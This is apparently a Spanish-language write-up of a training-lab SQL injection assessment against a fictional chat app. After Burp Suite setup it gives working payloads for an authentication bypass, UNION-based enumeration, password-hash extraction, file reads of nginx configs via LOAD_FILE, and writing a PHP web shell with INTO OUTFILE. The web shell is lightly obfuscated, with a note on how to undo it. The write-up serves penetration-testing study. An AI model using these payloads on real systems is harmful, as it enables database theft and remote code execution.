## Escenario

Has sido contratado por `chattr GmbH` para realizar un test de penetración de su aplicación web. A raíz de una brecha reciente en uno de sus principales competidores, están especialmente preocupados por las `vulnerabilidades de inyección SQL` y el daño que el descubrimiento y la explotación exitosa de este ataque podría causar a su imagen pública y a sus resultados.

Proporcionaron una dirección IP objetivo y ninguna información adicional sobre su sitio web. Realiza una evaluación centrada específicamente en probar vulnerabilidades de inyección SQL en la aplicación web desde un enfoque de “caja negra”.

![Página de login de Chattr con campos de usuario y contraseña, botón de inicio de sesión, y una persona hablando por teléfono en una oficina.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/1.png)

---

## Interceptando tráfico HTTPS con Burp Suite

La aplicación web de esta evaluación de habilidades usa `HTTPS`, que `Burp Suite` no puede interceptar por defecto. Para hacerlo, debes instalar la `Autoridad Certificadora (CA) de Burp Suite` en tu navegador o usar el `navegador integrado de Burp Suite`.

### Opción 1: Usar el navegador integrado de Burp Suite (Chromium)

Una forma de interceptar tráfico hacia sitios que usan HTTPS es usar el navegador integrado de Burp Suite. Para ello, simplemente navega a la pestaña `Proxy` y haz clic en `Open browser`. Además de interceptar tráfico HTTPS, el navegador integrado incluye algunas extensiones de Burp Suite preinstaladas, como [DOM Invader](https://portswigger.net/burp/documentation/desktop/tools/dom-invader), útil para identificar XSS basado en DOM.

![Burp Suite muestra una petición POST interceptada a la página de login de chattr con el usuario 'jsmith' y el campo de contraseña relleno.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/2.png)

### Opción 2: Instalar la CA de PortSwigger en tu propio navegador

Otra forma de interceptar tráfico hacia sitios que usan HTTPS es instalar la CA de Burp Suite en el navegador que prefieras. PortSwigger tiene un [artículo](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate) que documenta el proceso para `Chrome`, `Firefox` y `Safari`. Por ejemplo, veamos cómo funciona en `Firefox`.

Después de configurar tu navegador para usar Burp Suite como proxy (por defecto: `http://localhost:8080`), ve a `http://burpsuite`. Deberías ver la siguiente página:

![Página de bienvenida de Burp Suite Community Edition con el botón CA Certificate.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/3.png)

Haz clic en `CA Certificate` y guarda `cacert.der` en una ubicación conocida. Esta es la `CA de Burp Suite` que necesitarás importar en `Firefox` para que el navegador confíe en el proxy.

A continuación, ve a `Settings` y busca `"Certificates"`. Deberás hacer clic en el botón `View Certificates...` que se muestra abajo:

![Resultados de búsqueda 'certi' en los ajustes de Firefox con opciones para ver certificados y dispositivos de seguridad.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/4.png)

Dentro del diálogo `Certificate Manager`, abre la pestaña `Authorities` y haz clic en `Import`. Selecciona el archivo `cacert.der` que acabamos de descargar, marca ambas casillas y haz clic en `Ok` para importar la CA.

![Gestor de Certificados de Firefox en la pestaña Authorities, importando un certificado con opciones para confiar en la CA para sitios web y usuarios de email, con el botón Ok resaltado.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/5.png)

Luego podemos usar la extensión de Firefox [FoxyProxy](https://addons.mozilla.org/en-US/firefox/addon/foxyproxy-standard/) para cambiar la configuración del proxy de Firefox de forma rápida y sencilla. Esta extensión viene preinstalada en tu instancia de PwnBox y puede instalarse en tu propio Firefox visitando la [página de extensiones de Firefox](https://addons.mozilla.org/en-US/firefox/addon/foxyproxy-standard/) y haciendo clic en `Add to Firefox`.

Una vez añadida la extensión, podemos configurar el proxy web haciendo clic en su icono en la barra superior y seleccionando `Options`:

![Menú de FoxyProxy con opciones para "Options", "What's my IP?" y "Log".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/6.png)

En la página `Options`, haz clic en `Add` en el panel izquierdo y usa `127.0.0.1` como IP y `8080` como puerto, nómbralo `Burp` y haz clic en `Save`:

![Ajustes de Edit Proxy Burp/ZAP. Campos para título, color, tipo de proxy, dirección IP, puerto, usuario y contraseña. Botones Cancel, Save & add another, Save & edit patterns, Save.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/7.png)

Por último, haz clic en el icono del complemento `FoxyProxy` y selecciona `Burp`:

![Menú de FoxyProxy con Burp/ZAP activado. Opciones para "Options", "What's my IP?" y "Log".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/8.png)

Una vez hecho esto, ya deberíamos poder interceptar tráfico HTTPS en Burp Suite sin problemas.

![Burp Suite intercepta la petición POST a la página de login de chattr con el usuario 'jsmith' y el campo de contraseña relleno.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/33/sa/9.png)

---

## Saltando el registro de usuarios mediante inyección SQL

Durante el proceso de registro, la aplicación requiere un **código de invitación** para permitir la creación de nuevas cuentas.
La propia aplicación proporciona un **ejemplo del formato esperado** para ese código, lo que sugiere que el valor introducido se valida directamente contra una consulta SQL.

Al interceptar la petición con **Burp Suite**, observamos que el parámetro del código de invitación es vulnerable a **inyección SQL**.
Para confirmarlo, inyectamos una condición lógica que siempre se evalúa como verdadera:

`' OR '1'='1`

Este payload altera la lógica de la consulta original, haciendo que la validación del código de invitación se evalúe siempre como verdadera, ya que la condición `1=1` siempre se cumple.

Como resultado, el sistema acepta el código de invitación sin validarlo correctamente, permitiéndonos **saltar el mecanismo de registro** y crear una cuenta de usuario con éxito.

<img src="/budahacksecurity/uploads/md_images/database/sql.png" style="max-width:100%; border-radius:8px;">

---

## Identificando la vulnerabilidad de inyección SQL (basada en UNION)

Durante la funcionalidad de **búsqueda de usuarios admin**, observamos un comportamiento anómalo en la respuesta del chat, lo que sugiere la presencia de una **inyección SQL basada en UNION**.

---

### Identificando el número de columnas

Para determinar el número de columnas usadas en la consulta SQL original, enviamos el siguiente payload:

```sql
admin') UNION SELECT 1,2,3,4-- -
```

La aplicación devuelve el valor **3**, lo que indica que:

* La consulta original está compuesta por **4 columnas**
* La **tercera columna** es la que se refleja en la salida del chat

Esto confirma que cualquier información que queramos extraer debe inyectarse en la **columna 3** para que sea visible.

---

### Identificando el Sistema Gestor de Base de Datos (DBMS)

Una vez confirmada la vulnerabilidad, identificamos el DBMS usando el siguiente payload:

```sql
admin') UNION SELECT 1,2,@@version,4-- -
```

La aplicación devuelve:

```sql
10.11.11-MariaDB-0+deb12u1
```

Esto confirma que el backend está ejecutando **MariaDB**, que es compatible con la sintaxis de **MySQL**.

---

### Enumerando bases de datos

Ahora que conocemos el DBMS y la columna reflejada, enumeramos las bases de datos disponibles usando `INFORMATION_SCHEMA.SCHEMATA`:

```sql
admin') UNION SELECT 1,2,schema_name,4 FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

La aplicación muestra las siguientes bases de datos:

* `information_schema`
* `chattr`

Dado que `information_schema` es una base de datos interna del sistema, inferimos que **`chattr` corresponde a la base de datos usada por la aplicación web**.

Para confirmarlo, usamos la función `database()`:

```sql
admin') UNION SELECT 1,2,database(),4-- -
```

La respuesta es:

`chattr`

Esto confirma explícitamente que **`chattr` es la base de datos usada actualmente** por la aplicación, validándola como el objetivo correcto para la posterior enumeración de tablas y columnas.

---

## Enumerando tablas y columnas

Una vez identificada la base de datos de la aplicación (`chattr`), procedemos a enumerar sus tablas.

Usamos `INFORMATION_SCHEMA.TABLES`, que almacena información sobre todas las tablas del DBMS. El siguiente payload lista los nombres de tabla que pertenecen a `chattr`:

```sql
admin') UNION SELECT 1,2,TABLE_NAME,4 FROM INFORMATION_SCHEMA.TABLES 
WHERE table_schema='chattr'-- -
```

<img src="/budahacksecurity/uploads/md_images/database/sql2.png" style="max-width:100%; border-radius:8px;">

---

En la imagen anterior, podemos ver que obtenemos **3 tablas**: `Users`, `InvitationCodes` y `Messages`.

---

Tras identificar una tabla potencialmente sensible (`Users`), enumeramos sus columnas usando `INFORMATION_SCHEMA.COLUMNS`:

```bash
admin') union select 1,2,COLUMN_NAME,4 from INFORMATION_SCHEMA.COLUMNS where table_name='Users'-- -
```

<img src="/budahacksecurity/uploads/md_images/database/sql3.png" style="max-width:100%; border-radius:8px;">

---

La respuesta de la aplicación revela que la tabla `Users` contiene las siguientes columnas:

* `UserID`
* `Username`
* `Password`
* `InvitationCode`
* `AccountCreated`

La presencia de **`Username`** y **`Password`** indica que esta tabla almacena credenciales de usuario, mientras que **`InvitationCode`** confirma el mecanismo usado durante el registro.
Esto hace de la tabla `Users` un objetivo de alta prioridad para extraer información sensible.

---

## Obteniendo el hash de la contraseña del admin

### Extrayendo los hashes de contraseñas

Una vez identificadas las columnas de la tabla `Users`, extraemos los valores de la columna `Password`, que contiene los **hashes de las contraseñas de los usuarios**.

Lo hacemos de nuevo usando inyección SQL basada en UNION, apuntando directamente a la tabla `Users` dentro de la base de datos `chattr`:

```sql
admin') UNION SELECT 1,2,Password,User FROM chattr.Users-- -
```

<img src="/budahacksecurity/uploads/md_images/database/sql4.png" style="max-width:100%; border-radius:8px;">

---

## Identificando la ruta raíz del servidor web

Para identificar la ruta raíz del servidor web, primero necesitamos confirmar permisos de lectura. Veamos qué usuario de base de datos está usando la aplicación:

```sql
admin') union select 1, 2, user(), 4-- -
```

Vemos que el usuario de base de datos es:

```sql
chattr_dbUser@localhost
```

---

### Enumerando los privilegios del usuario de base de datos

Para identificar qué privilegios están asignados al usuario de base de datos usado por la aplicación, consultamos `INFORMATION_SCHEMA.USER_PRIVILEGES`:

```sql
admin') UNION SELECT 1,2,privilege_type,4 FROM information_schema.user_privileges-- -
```

La aplicación revela los privilegios disponibles. Solo obtenemos el privilegio **FILE**.

Como podemos leer archivos y ya sabemos que se trata de un servidor nginx, intentamos leer su archivo de configuración:

```sql
admin') union select 1, 2, LOAD_FILE("/etc/nginx/nginx.conf"), 4-- -
```

---

Vemos que la ruta raíz del servidor web se puede determinar revisando `/etc/nginx/sites-enabled/default`:

```sql
admin') UNION SELECT  1 ,  2 ,  LOAD_FILE ( "/etc/nginx/sites-enabled/default" ),  4 -- -
```

Donde encontramos la ruta raíz:

`root /var/www/chattr-prod`

---

## Web Shell

Ejecutamos el siguiente payload:

```sql
admin') UNION SELECT 1, 2, variable_name, variable_value FROM information_schema.global_variables where variable_name="secure_file_priv"-- -
```

Salida:

```sql
SECURE_FILE_PRIV
```

Observamos que el valor está vacío, lo que significa que podemos escribir y leer archivos desde cualquier ubicación.

Subimos la web shell (ofuscada abajo):

> **Nota:** el payload de la web shell aparece ofuscado con `{{}}` (p. ej. `sys{{}}tem`) para evitar falsos positivos de antivirus. Elimina las `{{}}` para usarlo.

```sql
admin') union select "",'<?php sys{{}}tem($_REQ{{}}UEST[0]); ?>', "", "" into outfile '/var/www/chattr-prod/shell.php'-- -
```

Obtenemos la flag:

<img src="/budahacksecurity/uploads/md_images/database/sql5.png" style="max-width:100%; border-radius:8px;">
